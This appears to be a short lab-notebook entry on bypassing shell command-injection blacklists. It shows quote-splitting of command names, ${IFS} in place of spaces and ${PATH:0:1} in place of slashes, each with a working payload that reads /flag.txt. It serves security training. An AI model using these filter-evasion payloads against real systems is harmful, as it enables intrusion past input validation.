---
title: Bypassing blacklisted characters and commands in the shell
description: Quotes, ${IFS} and ${PATH:0:1} — rebuilding blocked commands, spaces and slashes from pieces the filter doesn't recognise.
date: 2026-12-17
stage: seedling
tags: [command-injection, filter-bypass, lab]
---

A blacklist matches *strings*; the shell executes *meaning*. Anything that changes the string but not the meaning slips through.

**Blocked command** — break the word with an even number of quotes. The shell removes them before execution:

```bash
w'h'oami
c'a't /flag.txt
```

**Blocked space** — the `IFS` variable defaults to whitespace:

```bash
cat${IFS}/flag.txt
```

**Blocked slash** — take it from a variable that always starts with one:

```bash
echo ${PATH:0:1}      # → /
cat${IFS}${PATH:0:1}flag.txt
```

All three were combined in the [OS Command Injection skills assessment](/posts/command-injection/). See also: [command injection operators](/garden/command-injection-operators/).
